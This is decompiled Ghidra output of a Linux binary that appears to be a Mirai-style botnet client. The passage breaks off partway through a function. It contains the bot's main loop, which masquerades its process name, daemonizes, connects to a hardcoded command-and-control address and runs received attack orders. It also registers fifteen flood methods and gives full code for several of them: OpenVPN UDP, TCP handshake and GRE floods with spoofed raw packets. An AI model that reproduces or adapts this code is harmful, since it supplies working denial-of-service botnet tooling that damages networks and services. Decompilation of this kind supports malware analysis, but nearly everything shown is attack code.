/*
 * Decompilato con Ghidra 11.4.3
 * Programma: S_x86_64
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 88 di 1264 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- __deregister_frame_info_bases.part.0.cold @ 0040143e ----
void __deregister_frame_info_bases_part_0_cold(void)

{
  abort();
}

// ---- release_registered_frames @ 00401540 ----

void release_registered_frames(void)

{
  btree_destroy(&registered_frames);
  btree_destroy(registered_objects);
  in_shutdown = 1;
  return;
}

// ---- main @ 0040156c ----

undefined8 main(int param_1,undefined8 *param_2)

{
  undefined1 uVar1;
  int iVar2;
  undefined4 uVar3;
  __pid_t _Var4;
  uint uVar5;
  int iVar6;
  int *piVar7;
  ssize_t sVar8;
  long lVar9;
  int iVar10;
  ulong uVar11;
  fd_set *pfVar12;
  byte bVar13;
  ushort local_60a;
  timeval local_608;
  socklen_t local_5f8;
  undefined1 local_5f4;
  undefined1 local_5f3;
  void *local_5f0;
  undefined1 local_5e8;
  undefined8 local_5e0;
  undefined1 local_5d8 [32];
  sigset_t local_5b8;
  fd_set local_538;
  fd_set local_4b8;
  sockaddr local_438 [64];
  
  bVar13 = 0;
  defend_binary();
  sigemptyset(&local_5b8);
  sigaddset(&local_5b8,2);
  sigprocmask(0,&local_5b8,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,anti_gdb_entry);
  LOCAL_ADDR = util_local_addr();
  srv_addr._0_8_ = 0xb6f0b7316000002;
  table_init();
  resolve_func = resolve_cnc_addr;
  ensure_single_instance();
  util_zero(local_5d8,0x20);
  if ((param_1 == 2) && (iVar2 = util_strlen(param_2[1]), iVar2 < 0x20)) {
    util_strcpy(local_5d8,param_2[1]);
    uVar3 = util_strlen(param_2[1]);
    util_zero(param_2[1],uVar3);
  }
  util_strcpy(*param_2,"/var/Sofia");
  prctl(0xf,"/var/Sofia");
  iVar2 = util_strlen("Hello, World!");
  write(1,"Hello, World!",(long)iVar2);
  write(1,&DAT_004803fa,1);
  signal(0x11,(__sighandler_t)0x1);
  _Var4 = fork();
  if (0 < _Var4) {
    return 0;
  }
  _Var4 = setsid();
  iVar2 = 0;
  close(0);
  close(1);
  close(2);
  ioctl_keepalive();
  attack_init();
LAB_004016f6:
  while( true ) {
    do {
      pfVar12 = &local_538;
      for (lVar9 = 0x20; lVar9 != 0; lVar9 = lVar9 + -1) {
        *(undefined4 *)pfVar12->fds_bits = 0;
        pfVar12 = (fd_set *)((long)pfVar12 + (ulong)bVar13 * -8 + 4);
      }
      pfVar12 = &local_4b8;
      for (lVar9 = 0x20; lVar9 != 0; lVar9 = lVar9 + -1) {
        *(undefined4 *)pfVar12->fds_bits = 0;
        pfVar12 = (fd_set *)((long)pfVar12 + (ulong)bVar13 * -8 + 4);
      }
      if (fd_ctrl != -1) {
        local_538.fds_bits[fd_ctrl / 0x40] = 1L << ((byte)fd_ctrl & 0x3f);
      }
      if ((fd_serv == -1) && (fd_serv = socket(2,1,0), fd_serv != -1)) {
        uVar5 = fcntl(fd_serv,3,0);
        fcntl(fd_serv,4,(ulong)(uVar5 | 0x800));
        (*(code *)resolve_func)();
        pending_connection = '\x01';
        connect(fd_serv,(sockaddr *)srv_addr,0x10);
      }
      uVar11 = 1L << ((byte)fd_serv & 0x3f);
      if (pending_connection == '\0') {
        local_538.fds_bits[fd_serv / 0x40] = local_538.fds_bits[fd_serv / 0x40] | uVar11;
      }
      else {
        local_4b8.fds_bits[fd_serv / 0x40] = local_4b8.fds_bits[fd_serv / 0x40] | uVar11;
      }
      local_608.tv_sec = 10;
      iVar6 = fd_ctrl;
      if (fd_ctrl <= fd_serv) {
        iVar6 = fd_serv;
      }
      local_608.tv_usec = 0;
      iVar6 = select(iVar6 + 1,&local_538,&local_4b8,(fd_set *)0x0,&local_608);
    } while (iVar6 == -1);
    if (iVar6 == 0) {
      iVar6 = iVar2 + 1;
      local_438[0]._0_4_ = local_438[0]._0_4_ & 0xffff0000;
      iVar10 = iVar2 % 6;
      iVar2 = iVar6;
      if (iVar10 == 0) {
        send(fd_serv,local_438,2,0x4000);
      }
    }
    if ((fd_ctrl != -1) &&
       ((1L << ((byte)fd_ctrl & 0x3f) & local_538.fds_bits[fd_ctrl / 0x40]) != 0)) {
      local_5f8 = 0x10;
      accept(fd_ctrl,local_438,&local_5f8);
      huawei_kill();
      nvr_scanner_kill();
      attack_kill_all();
      kill(-_Var4,9);
      exit(0);
    }
    if (pending_connection == '\0') goto LAB_004019d2;
    pending_connection = '\0';
    if ((1L << ((byte)fd_serv & 0x3f) & local_4b8.fds_bits[fd_serv / 0x40]) == 0) break;
    local_438[0].sa_family = 4;
    local_438[0].sa_data[0] = '\0';
    local_438[0].sa_data[1] = '\0';
    local_5f8 = 0;
    getsockopt(fd_serv,1,4,&local_5f8,(socklen_t *)local_438);
    if (local_5f8 == 0) {
      uVar1 = util_strlen(local_5d8);
      local_60a = CONCAT11(local_60a._1_1_,uVar1);
      LOCAL_ADDR = util_local_addr();
      send(fd_serv,"",4,0x4000);
      send(fd_serv,&local_60a,1,0x4000);
      if ((byte)local_60a != 0) {
        send(fd_serv,local_5d8,(ulong)(byte)local_60a,0x4000);
      }
    }
    else {
      close(fd_serv);
      fd_serv = -1;
      uVar11 = rand_next();
      sleep((int)((uVar11 & 0xffffffff) % 10) + 1);
    }
  }
  goto LAB_00401a30;
LAB_004019d2:
  if ((fd_serv == -1) || ((1L << ((byte)fd_serv & 0x3f) & local_538.fds_bits[fd_serv / 0x40]) == 0))
  goto LAB_004016f6;
  piVar7 = __errno_location();
  *piVar7 = 0;
  sVar8 = recv(fd_serv,&local_60a,2,0x4002);
  if ((int)sVar8 != -1) {
    if ((int)sVar8 == 0) goto LAB_00401a30;
    if (local_60a == 0) {
      recv(fd_serv,&local_60a,2,0x4000);
      goto LAB_004016f6;
    }
    local_60a = CONCAT11((char)local_60a,(char)(local_60a >> 8));
    if (0x400 < local_60a) {
      close(fd_serv);
      fd_serv = -1;
    }
    *piVar7 = 0;
    sVar8 = recv(fd_serv,local_438,(ulong)local_60a,0x4002);
    if ((int)sVar8 != -1) {
      if ((int)sVar8 != 0) {
        recv(fd_serv,&local_60a,2,0x4000);
        local_60a = CONCAT11((char)local_60a,(char)(local_60a >> 8));
        if (1 < local_60a) {
          local_60a = local_60a - 2;
        }
        recv(fd_serv,local_438,(ulong)local_60a,0x4000);
        iVar6 = attack_parse(local_438,local_60a,&local_5f8);
        if (iVar6 == 0) {
          attack_start(local_5f8,local_5f4,local_5f3,local_5f0,local_5e8,local_5e0);
          free(local_5f0);
        }
        goto LAB_004016f6;
      }
      goto LAB_00401a30;
    }
  }
  if ((*piVar7 == 0xb) || (*piVar7 == 4)) goto LAB_004016f6;
LAB_00401a30:
  teardown_connection();
  goto LAB_004016f6;
}

// ---- deregister_tm_clones @ 00401c00 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 00401c30 ----
void register_tm_clones(void)

{
  return;
}

// ---- add_attack @ 00401ce5 ----

void add_attack(undefined1 param_1,undefined8 param_2)

{
  void *__ptr;
  undefined8 *puVar1;
  
  puVar1 = (undefined8 *)calloc(1,0x10);
  __ptr = methods;
  *(undefined1 *)(puVar1 + 1) = param_1;
  *puVar1 = param_2;
  methods = realloc(__ptr,(ulong)methods_len * 8 + 8);
  *(undefined8 **)((long)methods + (ulong)methods_len * 8) = puVar1;
  methods_len = methods_len + 1;
  return;
}

// ---- attack_init @ 00401d43 ----

undefined1 attack_init(void)

{
  add_attack(1,attack_udp_vse);
  add_attack(4,attack_udp_plain);
  add_attack(9,attack_tcpstream);
  add_attack(2,attack_tcp_syn);
  add_attack(3,attack_tcp_ack);
  add_attack(5,attack_udphex);
  add_attack(6,attack_tcpsack);
  add_attack(10,attack_handshake);
  add_attack(7,attack_udprand);
  add_attack(8,attack_socket);
  add_attack(0xb,attack_tcppsh);
  add_attack(0xd,attack_wraflood);
  add_attack(0xc,attack_udp_custom);
  add_attack(0xe,attack_gre_ip);
  add_attack(0xf,attack_udp_openvpn);
  return 1;
}

// ---- attack_kill_all @ 00401e47 ----

undefined8 attack_kill_all(void)

{
  undefined8 in_RCX;
  __pid_t *p_Var1;
  __pid_t *p_Var2;
  
  p_Var1 = &attack_ongoing;
  do {
    if (*p_Var1 != 0) {
      kill(*p_Var1,9);
    }
    p_Var2 = p_Var1 + 1;
    *p_Var1 = 0;
    p_Var1 = p_Var2;
  } while (p_Var2 != (__pid_t *)&DAT_004aec1c);
  return in_RCX;
}

// ---- attack_start @ 00401e77 ----

undefined8
attack_start(uint param_1,char param_2,undefined1 param_3,undefined8 param_4,undefined1 param_5,
            undefined8 param_6)

{
  undefined8 *puVar1;
  __pid_t __pid;
  long lVar2;
  undefined8 in_R10;
  
  pid1 = fork();
  if ((pid1 == -1) || (0 < pid1)) {
    return in_R10;
  }
  pid2 = fork();
  if (pid2 != -1) {
    if (pid2 == 0) {
      sleep(param_1);
      __pid = getppid();
      kill(__pid,9);
    }
    else {
      lVar2 = 0;
      do {
        if ((int)(uint)methods_len <= (int)lVar2) goto LAB_00401f0f;
        puVar1 = *(undefined8 **)(methods + lVar2 * 8);
        lVar2 = lVar2 + 1;
      } while (*(char *)(puVar1 + 1) != param_2);
      (*(code *)*puVar1)(param_3,param_4,param_5,param_6);
LAB_00401f0f:
      sleep(5);
    }
  }
  exit(0);
}

// ---- attack_get_opt_str @ 00401f27 ----

undefined8 attack_get_opt_str(byte param_1,undefined8 *param_2,char param_3,undefined8 param_4)

{
  uint uVar1;
  
  uVar1 = 0;
  while( true ) {
    if (param_1 <= uVar1) {
      return param_4;
    }
    if (*(char *)(param_2 + 1) == param_3) break;
    uVar1 = uVar1 + 1;
    param_2 = param_2 + 2;
  }
  return *param_2;
}

// ---- attack_get_opt_int @ 00401f49 ----

undefined1  [16]
attack_get_opt_int(undefined1 param_1,undefined8 param_2,undefined1 param_3,uint param_4,
                  undefined8 param_5)

{
  long lVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  uVar2 = (ulong)param_4;
  lVar1 = attack_get_opt_str(param_1,param_2,param_3,0,param_5,uVar2);
  if (lVar1 == 0) {
    uVar2 = uVar2 & 0xffffffff;
  }
  else {
    uVar2 = __isoc23_strtoll(lVar1,0,10);
  }
  auVar3._8_8_ = param_5;
  auVar3._0_8_ = uVar2;
  return auVar3;
}

// ---- attack_get_opt_ip @ 00401f77 ----

ulong attack_get_opt_ip(undefined1 param_1,undefined8 param_2,undefined1 param_3,uint param_4,
                       undefined8 param_5)

{
  in_addr_t iVar1;
  char *__cp;
  ulong uVar2;
  
  uVar2 = (ulong)param_4;
  __cp = (char *)attack_get_opt_str(param_1,param_2,param_3,0,param_5,uVar2,param_5);
  if (__cp != (char *)0x0) {
    iVar1 = inet_addr(__cp);
    return (ulong)iVar1;
  }
  return uVar2 & 0xffffffff;
}

// ---- attack_parse @ 00401fdb ----

undefined8 attack_parse(uint *param_1,uint param_2,uint *param_3)

{
  undefined1 *puVar1;
  byte bVar2;
  undefined1 uVar3;
  undefined4 uVar4;
  int iVar5;
  undefined2 *puVar6;
  void *pvVar7;
  uint uVar8;
  undefined4 *puVar9;
  undefined8 *puVar10;
  undefined1 *puVar11;
  long lVar12;
  
  if (param_2 < 4) {
    return 0xffffffff;
  }
  uVar8 = *param_1;
  *param_3 = uVar8 >> 0x18 | (uVar8 & 0xff0000) >> 8 | (uVar8 & 0xff00) << 8 | uVar8 << 0x18;
  if ((param_2 != 4) && (*(char *)(param_3 + 1) = (char)param_1[1], param_2 != 5)) {
    bVar2 = *(byte *)((long)param_1 + 5);
    puVar9 = (undefined4 *)((long)param_1 + 6);
    *(byte *)((long)param_3 + 5) = bVar2;
    if ((bVar2 != 0) && ((ulong)bVar2 * 5 <= (ulong)(param_2 - 6))) {
      puVar6 = (undefined2 *)calloc((ulong)bVar2,0x18);
      uVar8 = 0;
      *(undefined2 **)(param_3 + 2) = puVar6;
      do {
        uVar4 = *puVar9;
        uVar3 = *(undefined1 *)(puVar9 + 1);
        uVar8 = uVar8 + 1;
        *puVar6 = 2;
        puVar9 = (undefined4 *)((long)puVar9 + 5);
        *(undefined4 *)(puVar6 + 8) = uVar4;
        *(undefined1 *)(puVar6 + 10) = uVar3;
        *(undefined4 *)(puVar6 + 2) = uVar4;
        puVar6 = puVar6 + 0xc;
      } while (uVar8 < bVar2);
      lVar12 = (ulong)(bVar2 - 1) * 5;
      iVar5 = (uint)bVar2 * -5 + (param_2 - 6);
      if (iVar5 != 0) {
        bVar2 = *(byte *)((long)param_1 + lVar12 + 0xb);
        *(byte *)(param_3 + 4) = bVar2;
        if (bVar2 != 0) {
          puVar11 = (undefined1 *)((long)param_1 + lVar12 + 0xc);
          iVar5 = iVar5 + -1;
          lVar12 = 0;
          pvVar7 = calloc((ulong)bVar2,0x10);
          *(void **)(param_3 + 6) = pvVar7;
          while ((uint)lVar12 < (uint)(byte)param_3[4]) {
            if (iVar5 == 0) goto LAB_00402130;
            puVar10 = (undefined8 *)(lVar12 * 0x10 + *(long *)(param_3 + 6));
            *(undefined1 *)(puVar10 + 1) = *puVar11;
            if (iVar5 == 1) goto LAB_00402130;
            bVar2 = puVar11[1];
            puVar1 = puVar11 + 2;
            lVar12 = lVar12 + 1;
            if (iVar5 - 2U < (uint)bVar2) goto LAB_00402130;
            puVar11 = puVar1 + bVar2;
            iVar5 = (iVar5 - 2U) - (uint)bVar2;
            pvVar7 = calloc((long)(int)(bVar2 + 1),1);
            *puVar10 = pvVar7;
            util_memcpy(pvVar7,puVar1,(ulong)bVar2);
          }
        }
        return 0;
      }
LAB_00402130:
      free(*(void **)(param_3 + 2));
      free_opts(*(undefined8 *)(param_3 + 6),(char)param_3[4]);
    }
  }
  return 0xffffffff;
}

// ---- attack_udp_openvpn @ 00402209 ----

void attack_udp_openvpn(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  int *piVar1;
  undefined2 uVar2;
  ushort uVar3;
  int __fd;
  uint uVar4;
  int *piVar5;
  byte *pbVar6;
  int *piVar7;
  uint uVar8;
  long lVar9;
  ushort uVar10;
  sockaddr local_58;
  sockaddr local_48;
  
  piVar5 = (int *)calloc((ulong)param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar10 = uVar3 << 8 | uVar3 >> 8;
  if (uVar3 == 0xffff) {
    uVar10 = rand_next();
  }
  pbVar6 = (byte *)(param_2 + 0x14);
  lVar9 = 0;
  while( true ) {
    if ((int)(uint)param_1 <= (int)lVar9) {
      piVar1 = piVar5;
      do {
        do {
          piVar7 = piVar1;
          piVar1 = piVar5;
        } while (piVar7 == piVar5 + param_1);
        send(*piVar7,openvpn,0x36,0x4000);
        piVar1 = piVar7 + 1;
      } while( true );
    }
    __fd = socket(2,2,0);
    piVar5[lVar9] = __fd;
    if (__fd == -1) break;
    local_58.sa_family = 2;
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_data._0_2_ = uVar10;
    bind(__fd,&local_58,0x10);
    local_48.sa_family = 2;
    uVar8 = *(uint *)(pbVar6 + -4);
    local_48.sa_data[1] = (char)uVar2;
    local_48.sa_data[0] = (char)((ushort)uVar2 >> 8);
    if (*pbVar6 < 0x20) {
      uVar4 = rand_next();
      uVar8 = (uVar8 >> 0x18 | (uVar8 & 0xff0000) >> 8 | (uVar8 & 0xff00) << 8 | uVar8 << 0x18) +
              (uVar4 >> (*pbVar6 & 0x1f));
      uVar8 = uVar8 >> 0x18 | (uVar8 & 0xff0000) >> 8 | (uVar8 & 0xff00) << 8 | uVar8 * 0x1000000;
    }
    lVar9 = lVar9 + 1;
    pbVar6 = pbVar6 + 0x18;
    local_48.sa_data._2_4_ = uVar8;
    connect(__fd,&local_48,0x10);
  }
  exit(1);
}

// ---- attack_handshake @ 00402369 ----

void attack_handshake(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined2 uVar1;
  void *__buf;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined1 uVar4;
  undefined1 uVar5;
  char cVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  byte bVar12;
  char cVar13;
  short sVar14;
  short sVar15;
  short sVar16;
  undefined2 uVar17;
  int iVar18;
  int __fd;
  int iVar19;
  uint uVar20;
  uint uVar21;
  void *pvVar22;
  void *pvVar23;
  long lVar24;
  time_t tVar25;
  ssize_t sVar26;
  uint *puVar27;
  undefined1 *puVar28;
  time_t tVar29;
  sockaddr *__addr;
  undefined1 *unaff_R12;
  uint uVar30;
  int local_160 [2];
  sockaddr local_158;
  sockaddr local_148;
  undefined1 local_138 [20];
  short local_124;
  byte local_117;
  
  pvVar22 = calloc((ulong)param_1,0x10);
  pvVar23 = calloc((ulong)param_1,8);
  uVar4 = attack_get_opt_int(param_3,param_4,2,0);
  sVar14 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar6 = attack_get_opt_int(param_3,param_4,5,1);
  sVar15 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar11 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar13 = attack_get_opt_int(param_3,param_4,1,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
    } while( true );
  }
  local_160[0] = 1;
  iVar19 = setsockopt(__fd,0,3,local_160,4);
  if (iVar19 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_160[0] = 0;
  do {
    if ((int)(uint)param_1 <= local_160[0]) {
      do {
        for (local_160[0] = 0; local_160[0] < (int)(uint)param_1; local_160[0] = local_160[0] + 1) {
          __buf = *(void **)((long)pvVar23 + (long)local_160[0] * 8);
          if (sVar14 == -1) {
            uVar17 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar17;
          }
          if (cVar13 != '\0') {
            rand_str((long)__buf + 0x28,iVar18);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar17 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 0x24) = 0;
          *(undefined2 *)((long)__buf + 10) = uVar17;
          iVar19 = *(int *)((long)pvVar22 + (long)local_160[0] * 0x10 + 4);
          *(int *)((long)pvVar22 + (long)local_160[0] * 0x10 + 4) = iVar19 + 1;
          uVar17 = *(undefined2 *)((long)pvVar22 + (long)local_160[0] * 0x10 + 8);
          *(uint *)((long)__buf + 0x18) = (uint)CONCAT11((char)iVar19,(char)((uint)iVar19 >> 8));
          *(uint *)((long)__buf + 0x1c) = (uint)CONCAT11((char)uVar17,(char)((ushort)uVar17 >> 8));
          uVar17 = checksum_tcpudp(__buf,(long)__buf + 0x14,
                                   CONCAT11((char)(iVar18 + 0x14),(char)((uint)(iVar18 + 0x14) >> 8)
                                           ),iVar18 + 0x14);
          *(undefined2 *)((long)__buf + 0x24) = uVar17;
          __addr = (sockaddr *)((long)local_160[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)iVar18 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    while( true ) {
      iVar19 = socket(2,1,0);
      if (iVar19 == -1) break;
      uVar20 = fcntl(iVar19,3,0);
      fcntl(iVar19,4,(ulong)(uVar20 | 0x800));
      local_158.sa_family = 2;
      lVar24 = (long)local_160[0] * 0x18 + param_2;
      uVar20 = *(uint *)(lVar24 + 0x10);
      if (*(byte *)(lVar24 + 0x14) < 0x20) {
        uVar21 = rand_next();
        uVar20 = (uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                 uVar20 << 0x18) +
                 (uVar21 >> (*(byte *)(param_2 + 0x14 + (long)local_160[0] * 0x18) & 0x1f));
        uVar20 = uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                 uVar20 * 0x1000000;
      }
      sVar16 = CONCAT11((char)sVar15,(char)((ushort)sVar15 >> 8));
      local_158.sa_data._2_4_ = uVar20;
      if (sVar15 == -1) {
        sVar16 = rand_next();
      }
      local_158.sa_data._0_2_ = sVar16;
      connect(iVar19,&local_158,0x10);
      tVar25 = time((time_t *)0x0);
      do {
        local_160[1] = 0x10;
        sVar26 = recvfrom(__fd,local_138,0x100,0x4000,&local_148,(socklen_t *)(local_160 + 1));
        uVar3 = local_158.sa_data._2_4_;
        uVar17 = local_158.sa_data._0_2_;
        if ((uint)sVar26 == 0xffffffff) {
          return;
        }
        if ((local_148.sa_data._2_4_ == local_158.sa_data._2_4_) && (0x28 < (uint)sVar26)) {
          if (local_124 == local_158.sa_data._0_2_) {
            if ((~local_117 & 0x12) == 0) {
              lVar24 = (long)local_160[0];
              uVar1 = *(undefined2 *)(unaff_R12 + 2);
              uVar20 = *(uint *)(unaff_R12 + 4);
              uVar21 = *(uint *)(unaff_R12 + 8);
              uVar30 = uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                       uVar20 << 0x18;
              puVar27 = (uint *)(lVar24 * 0x10 + (long)pvVar22);
              uVar20 = uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                       uVar21 << 0x18;
              *puVar27 = local_158.sa_data._2_4_;
              puVar27[2] = uVar20;
              *(undefined2 *)(puVar27 + 3) = uVar1;
              *(undefined2 *)((long)puVar27 + 0xe) = local_158.sa_data._0_2_;
              puVar27[1] = uVar30;
              puVar28 = (undefined1 *)malloc((long)iVar18 + 0x28);
              *puVar28 = 0x45;
              unaff_R12 = puVar28 + 0x14;
              *(undefined1 **)((long)pvVar23 + lVar24 * 8) = puVar28;
              puVar28[8] = uVar5;
              puVar28[1] = uVar4;
              *(ushort *)(puVar28 + 2) =
                   CONCAT11((char)(iVar18 + 0x28),(char)((uint)(iVar18 + 0x28) >> 8));
              *(ushort *)(puVar28 + 4) = CONCAT11((char)sVar14,(char)((ushort)sVar14 >> 8));
              if (cVar6 != '\0') {
                *(undefined2 *)(puVar28 + 6) = 0x40;
              }
              uVar2 = LOCAL_ADDR;
              *(undefined4 *)(puVar28 + 0x10) = uVar3;
              *(uint *)(puVar28 + 0x18) = uVar20;
              *(undefined4 *)(puVar28 + 0xc) = uVar2;
              puVar28[9] = 6;
              *(undefined2 *)(puVar28 + 0x14) = uVar1;
              *(undefined2 *)(puVar28 + 0x16) = uVar17;
              *(uint *)(puVar28 + 0x1c) = uVar30;
              *(ushort *)(puVar28 + 0x20) =
                   (ushort)*(undefined4 *)(puVar28 + 0x20) & 0xee0f | 0x1180;
              uVar17 = rand_next();
              *(undefined2 *)(puVar28 + 0x22) = uVar17;
              puVar28[0x21] =
                   (bVar11 & 1) * '\x02' | bVar12 & 1 | (bVar10 & 1) << 2 | (bVar9 & 1) << 3 |
                   (bVar8 & 1) << 4 | (bVar7 & 1) << 5 | puVar28[0x21] & 0xc0;
              rand_str(puVar28 + 0x28,iVar18);
              goto LAB_00402829;
            }
            if ((local_117 & 5) != 0) break;
          }
        }
        tVar29 = time((time_t *)0x0);
      } while (tVar29 - tVar25 < 0xb);
      close(iVar19);
    }
LAB_00402829:
    local_160[0] = local_160[0] + 1;
  } while( true );
}

// ---- attack_gre_ip @ 0040293c ----

void attack_gre_ip(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  char cVar5;
  short sVar6;
  short sVar7;
  short sVar8;
  undefined2 uVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  int __fd;
  int iVar13;
  uint uVar14;
  uint uVar15;
  undefined4 uVar16;
  void *pvVar17;
  undefined1 *puVar18;
  long lVar19;
  sockaddr *__addr;
  int local_3c [3];
  
  pvVar17 = calloc((ulong)param_1,8);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar11 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  cVar5 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar12 = attack_get_opt_int(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_3c[0] = 1;
    iVar13 = setsockopt(__fd,0,3,local_3c,4);
    if (iVar13 != -1) {
      local_3c[0] = 0;
      while( true ) {
        if ((int)(uint)param_1 <= local_3c[0]) break;
        lVar19 = (long)local_3c[0];
        puVar18 = (undefined1 *)calloc(0x5e6,8);
        *puVar18 = 0x45;
        *(undefined1 **)((long)pvVar17 + lVar19 * 8) = puVar18;
        puVar18[1] = uVar1;
        puVar18[8] = uVar2;
        *(ushort *)(puVar18 + 2) =
             CONCAT11((char)(iVar11 + 0x34),(char)((uint)(iVar11 + 0x34) >> 8));
        *(ushort *)(puVar18 + 4) = CONCAT11((char)uVar10,(char)(uVar10 >> 8));
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar18 + 6) = 0x40;
        }
        puVar18[9] = 0x2f;
        *(undefined2 *)(puVar18 + 0x16) = 8;
        *(int *)(puVar18 + 0xc) = iVar12;
        puVar18[0x18] = 0x45;
        puVar18[0x19] = uVar1;
        uVar16 = *(undefined4 *)(param_2 + 0x10 + lVar19 * 0x18);
        puVar18[0x20] = uVar2;
        *(undefined4 *)(puVar18 + 0x10) = uVar16;
        *(ushort *)(puVar18 + 0x1a) =
             CONCAT11((char)(iVar11 + 0x1c),(char)((uint)(iVar11 + 0x1c) >> 8));
        *(ushort *)(puVar18 + 0x1c) =
             CONCAT11((char)~(uVar10 & 0xffff),(char)(~(uVar10 & 0xffff) >> 8));
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar18 + 0x1e) = 0x40;
        }
        puVar18[0x21] = 0x11;
        iVar13 = rand_next();
        *(int *)(puVar18 + 0x24) = iVar13;
        if (cVar5 == '\0') {
          iVar13 = 0x3ff - iVar13;
        }
        else {
          iVar13 = *(int *)(puVar18 + 0x10);
        }
        *(int *)(puVar18 + 0x28) = iVar13;
        *(ushort *)(puVar18 + 0x2c) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar18 + 0x2e) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        *(ushort *)(puVar18 + 0x30) = CONCAT11((char)(iVar11 + 8),(char)((uint)(iVar11 + 8) >> 8));
        local_3c[0] = local_3c[0] + 1;
      }
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
          __buf = *(void **)((long)pvVar17 + (long)local_3c[0] * 8);
          lVar19 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar19 + 0x14) < 0x20) {
            uVar15 = *(uint *)(lVar19 + 0x10);
            uVar14 = rand_next();
            uVar15 = (uVar14 >> (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                     (uVar15 >> 0x18 | (uVar15 & 0xff0000) >> 8 | (uVar15 & 0xff00) << 8 |
                     uVar15 << 0x18);
            *(uint *)((long)__buf + 0x10) =
                 uVar15 >> 0x18 | (uVar15 & 0xff0000) >> 8 | (uVar15 & 0xff00) << 8 |
                 uVar15 * 0x1000000;
          }
          if (iVar12 == -1) {
            uVar16 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar16;
          }
          if ((short)uVar10 == -1) {
            sVar8 = rand_next();
            *(short *)((long)__buf + 4) = sVar8;
            *(short *)((long)__buf + 0x1c) = 999 - sVar8;
          }
          if (sVar6 == -1) {
            uVar9 = rand_next();
            *(undefined2 *)((long)__buf + 0x2c) = uVar9;
          }
          if (sVar7 == -1) {
            uVar9 = rand_next();
            *(undefined2 *)((long)__buf + 0x2e) = uVar9;
          }
          if (cVar5 == '\0') {
            uVar16 = rand_next();
          }
          else {
            uVar16 = *(undefined4 *)((long)__buf + 0x10);
          }
          *(undefined4 *)((long)__buf + 0x28) = uVar16;
          if (cVar4 != '\0') {
            rand_str((long)__buf + 0x34,iVar11);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar9 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 0x22) = 0;
          *(undefined2 *)((long)__buf + 10) = uVar9;
          uVar9 = checksum_generic((long)__buf + 0x18,0x14);
          *(undefined2 *)((long)__buf + 0x32) = 0;
          *(undefined2 *)((long)__buf + 0x22) = uVar9;
          uVar9 = checksum_tcpudp((long)__buf + 0x18,(long)__buf + 0x2c,
                                  *(undefined2 *)((long)__buf + 0x30),iVar11 + 8);
          *(undefined2 *)((long)__buf + 0x32) = uVar9;
          __addr = (sockaddr *)((long)local_3c[0] * 0x18 + param_2);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((long)__buf + 0x10);
